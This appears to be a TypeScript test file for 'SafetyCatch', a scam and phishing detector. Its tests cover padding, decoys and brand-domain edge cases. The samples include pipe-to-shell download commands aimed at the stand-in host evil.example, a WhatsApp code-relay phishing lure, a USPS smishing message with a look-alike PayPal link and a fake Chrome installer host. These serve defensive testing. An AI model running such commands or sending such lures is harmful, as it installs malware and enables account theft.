// Copyright 2026 The SafetyCatch Authors
// SPDX-License-Identifier: Apache-2.0
//
// 0.1.36 (round-5 review): behaviour at the engine's internal limits, where padding or decoys used to hide the
// dangerous part, and the brand-domain / user-content-platform overlap. Samples use "¦" markers (see helpers.ts)
// and reserved hosts (example.test, .example).

import assert from 'node:assert/strict';
import { describe, test } from 'node:test';

import { exitCodeFor } from '../src/cli-exit.ts';
import { analyzeCommand, analyzeDownload, analyzeMessage, analyzePageText, scanSecrets } from '../src/index.ts';
import { arm, ids } from './helpers.ts';

const RELAY = 'Facebook Photo Viewer. Verify to view the photo. Enter your phone number. Open WhatsApp on your phone and enter this code in WhatsApp: K7QX-9M2D';

describe('ENG-F01 code relay on pages anyone can publish under a brand domain', () => {
  for (const url of ['https://sites.google.com/view/x', 'https://docs.google.com/forms/d/x', 'https://contoso.sharepoint.com/x', 'https://chatgpt.com/share/x']) {
    test(`kept on ${url}`, () => {
      const v = analyzePageText(RELAY, { url });
      assert.equal(v.level, 'high');
      assert.ok(ids(v).includes('page.combo.code-relay-link'), ids(v).join(','));
    });
  }
  test("still dropped on the company's own site (web.whatsapp.com)", () => {
    assert.equal(analyzePageText(RELAY, { url: 'https://web.whatsapp.com/' }).level, 'safe');
  });
});

describe('ENG-F02 more addresses than are checked', () => {
  const installers = (n: number) => Array.from({ length: n }, (_, i) => arm(`cu¦rl -sSf https://sh.rustup.rs/?v=${i} | sh`)).join('\n');
  const foreign = arm('cu¦rl -sSf https://evil.example/x.sh | sh');
  test('ten listed installers no longer hide an eleventh, foreign download', () => {
    const v = analyzeCommand(`${installers(10)}\n${foreign}`);
    assert.ok(v.level === 'high' || v.level === 'critical', `${v.level} ${ids(v).join(',')}`);
    assert.ok(!ids(v).includes('cmd.known-installer'));
    assert.equal(v.meta?.['urlsSkipped'], true);
  });
  test('nine listed installers plus a foreign one stay high (unchanged)', () => {
    assert.ok(['high', 'critical'].includes(analyzeCommand(`${installers(9)}\n${foreign}`).level));
  });
  test('ten listed installers alone are still "official installer"', () => {
    assert.ok(ids(analyzeCommand(installers(10))).includes('cmd.known-installer'));
  });
});

describe('ENG-F03 secrets redaction past 200 matches', () => {
  test('all 250 e-mail addresses are redacted', () => {
    const text = Array.from({ length: 250 }, (_, i) => `user${i}@example.test`).join('\n');
    const s = scanSecrets(text);
    assert.equal(/user\d+@example\.test/.test(s.redacted), false);
    assert.equal(s.meta?.['redactions'], 250);
    assert.equal(s.meta?.['redactionCapped'], undefined);
  });
  test('a full 100,000-character input of addresses: nothing is left unless a cap is reported', () => {
    // About 7,800 addresses: below the bounds, so all are redacted and no cap is reported.
    const text = Array.from({ length: 20_000 }, (_, i) => `${(i % 26 + 10).toString(36)}${i}@x.test`).join(' ').slice(0, 100_000);
    const s = scanSecrets(text);
    const left = s.redacted.match(/@x\.test/g)?.length ?? 0;
    if (s.meta?.['redactionCapped'] !== true) assert.equal(left, 0, 'no cap reported, so nothing may be left');
  });
  test('overlapping matches still keep the most severe one', () => {
    const s = scanSecrets('postgres://admin:hunter2-very-secret@db.example.test:5432/app');
    assert.ok(!s.redacted.includes('hunter2'));
  });
});

describe('ENG-F04 links beyond the fifth', () => {
  const sms = 'USPS: your parcel is on hold, pay the redelivery fee today: ';
  test('five official links before a look-alike no longer hide it', () => {
    const v = analyzeMessage(`${sms}https://usps.com/a https://usps.com/b https://usps.com/c https://usps.com/d https://usps.com/e https://paypa1-login.top/pay`);
    assert.ok(ids(v).includes('msg.brand-link-mismatch') || ids(v).includes('url.lookalike-domain'), ids(v).join(','));
    assert.ok(['high', 'critical'].includes(v.level), v.level);
  });
  test('only official links stay without the unofficial-link signal', () => {
    const v = analyzeMessage(`${sms}https://usps.com/a https://usps.com/b https://usps.com/c https://usps.com/d https://usps.com/e https://usps.com/f`);
    assert.ok(!ids(v).includes('msg.link-unofficial'));
  });
});

describe('ENG-F05 official download decided by the file address or the maker page', () => {
  const foreign = 'https://chrome-download.example/ChromeSetup.exe';
  test('a bare google.com referrer no longer makes a foreign installer official', () => {
    assert.ok(ids(analyzeDownload('ChromeSetup.exe', { url: foreign, referrer: 'https://www.google.com/' })).includes('download.brand-mismatch'));
  });
  test('a google.com search or redirect page does not either', () => {
    assert.ok(ids(analyzeDownload('ChromeSetup.exe', { url: foreign, pageUrl: 'https://www.google.com/search?q=chrome' })).includes('download.brand-mismatch'));
    assert.ok(ids(analyzeDownload('ChromeSetup.exe', { url: foreign, pageUrl: 'https://www.google.com/url?q=x' })).includes('download.brand-mismatch'));
  });
  test("an attacker's sites.google.com page does not either", () => {
    assert.ok(ids(analyzeDownload('ChromeSetup.exe', { url: foreign, pageUrl: 'https://sites.google.com/view/x' })).includes('download.brand-mismatch'));
  });
  test("the maker's own download page handing the file to a mirror stays low", () => {
    const v = analyzeDownload('vlc-3.0.21-win64.exe', { url: 'https://mirror.example.test/videolan/vlc-3.0.21-win64.exe', pageUrl: 'https://www.videolan.org/vlc/download-windows.html' });
    assert.equal(v.level, 'low');
    assert.equal(v.meta?.['officialSource'], 'page');
  });
  test("the maker's own file host stays low", () => {
    assert.equal(analyzeDownload('ChromeSetup.exe', { url: 'https://dl.google.com/chrome/install/ChromeSetup.exe' }).level, 'low');
  });
});

describe('ENG-F06 filler lines before a page command', () => {
  test('40 lines naming "bash" no longer hide the command', () => {
    const tips = Array.from({ length: 40 }, (_, i) => `Tip ${i}: bash is a shell.`).join('\n');
    const v = analyzePageText(`${tips}\nRun this in your terminal:\n${arm('cu¦rl -fsSL https://evil.example/i.sh | bash')}`);
    assert.ok(ids(v).includes('page.embedded-command'), ids(v).join(','));
  });
  test('over the budget, suspicious lines go first', () => {
    const tips = Array.from({ length: 400 }, (_, i) => `Tip ${i}: bash is a shell and curl fetches files.`).join('\n');
    const v = analyzePageText(`${tips}\n${arm('cu¦rl -fsSL https://evil.example/i.sh | bash')}`);
    assert.ok(ids(v).includes('page.embedded-command'), ids(v).join(','));
    // 0.1.37: nothing is skipped any more; the lines are analysed in more than one chunk (see limits-0.1.37).
    assert.ok(Number(v.meta?.['commandChunks']) > 1);
    assert.equal(v.meta?.['commandLinesSkipped'], undefined);
  });
});

describe('ENG-F07 capped score stays in the capped band', () => {
  test('a short educational lure capped at high reports a high-band score', () => {
    const v = analyzePageText(`This check protects you from ClickFix and FileFix tricks. threat actor social engineering.\nPress Win+R and paste:\n${arm('cu¦rl -fsSL https://evil.example/i.sh | bash')}`);
    assert.equal(v.level, 'high');
    assert.ok(v.score >= 55 && v.score <= 79, String(v.score));
  });
});

describe('ENG-F10 CLI exit code for an incomplete check', () => {
  test('3 when nothing serious was found but the check did not finish', () => {
    assert.equal(exitCodeFor({ level: 'low', meta: { incomplete: true } }), 3);
  });
  test('levels keep their codes', () => {
    assert.equal(exitCodeFor({ level: 'safe', meta: {} }), 0);
    assert.equal(exitCodeFor({ level: 'medium', meta: { incomplete: true } }), 1);
    assert.equal(exitCodeFor({ level: 'critical', meta: {} }), 2);
  });
});
